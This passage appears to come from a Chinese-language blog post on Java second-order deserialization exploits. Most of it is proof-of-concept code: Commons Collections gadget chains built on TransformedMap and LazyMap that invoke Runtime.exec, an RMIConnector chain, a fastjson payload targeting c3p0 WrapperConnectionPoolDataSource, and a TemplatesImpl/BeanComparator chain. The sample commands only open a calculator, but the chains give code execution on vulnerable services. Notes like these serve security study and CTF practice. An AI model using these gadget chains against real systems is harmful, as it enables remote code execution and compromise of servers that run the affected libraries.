        RMIConnector rmiConnector = new RMIConnector(jmxServiceURL, null);

        InvokerTransformer invokerTransformer = new InvokerTransformer("connect", null, null);

        HashMap<Object, Object> map = new HashMap<>();
        ConstantTransformer constantTransformer = new ConstantTransformer(rmiConnector);
        Map<Object, Object> outmap = TransformedMap.decorate(map, null,invokerTransformer);
        map.put("value", "value");
        Map outoutmap = TransformedMap.decorate(outmap,null,constantTransformer);

        Class test = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor construct=test.getDeclaredConstructor(Class.class,Map.class);
        construct.setAccessible(true);
        Object obj = construct.newInstance(Retention.class,outoutmap);

        serialize(obj);
        unserialize("ser.bin");
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }

    public static Object unserialize(String Filename) throws IOException,ClassNotFoundException{
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }

    public static void setFieldValue(Object obj,String name,Object value)throws Exception {
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);
    }
    public static HashMap getObject() throws Exception{
        Transformer[] transformers = new Transformer[]{
                new org.apache.commons.collections.functors.ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        HashMap<Object,Object> map = new HashMap<>();
        Map<Object,Object> lazymap = LazyMap.decorate(map,new org.apache.commons.collections.functors.ConstantTransformer(1));
        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazymap,"aaa");
        HashMap<Object,Object> map2 = new HashMap<>();
        map2.put(tiedMapEntry,"bbb");
        lazymap.remove("aaa");
        Class lazyMapClass = LazyMap.class;
        Field factoryField = lazyMapClass.getDeclaredField("factory");
        factoryField.setAccessible(true);
        factoryField.set(lazymap,chainedTransformer);
        return map2;
    }
}
```

这里没有选择构造一个数组，而是使用了两次TransformedMap包裹

### 分析

我们普通的链子是这样的

```
AnnotationInvocationHandler.readObject->AbstractInputCheckedMapDecorator.setValue->TransformedMap.checkSetValue->InvokerTransformer.transform
```

想要执行我们的语句，也就是让value的值变成恶意的对象connect

查看AbstractInputCheckedMapDecorator的函数

![image-20240303161536203](./images/12.webp)

如果把我们的对象存放在ConstantTransformer里面，这里就会进入ConstantTransformer的transform里面，会返回构造他的函数参数，也就是这个对象本身

![image-20240303163344218](./images/13.webp)

但是在正常的链子里面，即使我们获得了我们的恶意对象，由于map的是hashmap，就会直接走入到hashmap里面

我们如果使用TransformedMap作为map传入，这样又让他进入一次AbstractInputCheckedMapDecorator.setValue，触发我们的注入

```
第一次transform获取ConstantTransformer包裹的RMIConnector，放在value里面。然后transform我们二次用ConstantTransformer包裹的“connect“,传入,触发我们的rmi链子
```

### 后话

> 这条链子感觉有点鸡肋，想要触发我们的connect方法，就需要用到任意方法调用，但是如果能任意方法调用，我为啥不能直接rce呢
>
> 除非是存在cc链的相关依赖，但是黑名单？为了出题而出题吧

## WrapperConnectionPoolDataSource

fastjson<1.2.47

```
{
    "rand1": {
        "@type": "java.lang.Class",
        "val": "com.mchange.v2.c3p0.WrapperConnectionPoolDataSource"
    },
    "rand2": {
        "@type": "com.mchange.v2.c3p0.WrapperConnectionPoolDataSource",
        "userOverridesAsString": "HexAsciiSerializedMap:hexstring;",
    }
}
```

### poc

```java
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.beanutils.BeanComparator;
import java.util.PriorityQueue;
import static util.Tool.*;

public class Hex {
    public static void main(String[] args) throws Exception{
        TemplatesImpl obj = new TemplatesImpl();
        setFieldValue(obj, "_bytecodes", new byte[][]{
                payload("mate-calc").toBytecode()});
        setFieldValue(obj, "_name", "Poria");
        setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());

        BeanComparator comparator = new BeanComparator(null, String.CASE_INSENSITIVE_ORDER);
        PriorityQueue<Object> queue = new PriorityQueue<Object>(2, comparator);
        queue.add("1");
        queue.add("1");

        setFieldValue(comparator, "property", "outputProperties");
        setFieldValue(queue, "queue", new Object[]{obj, null});

        run(queue, "debug", "hex");
    }
}
```

### 参考

[二次反序列化 看我一命通关 - 跳跳糖 (tttang.com)](https://tttang.com/archive/1701/#toc_c3p0_hex)

[首页|Aiwin](https://www.aiwin.fun/)v

[反序列化篇之ROME - Longlone’s Blog](https://longlone.top/%E5%AE%89%E5%85%A8/java/java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E7%AF%87%E4%B9%8BROME/)
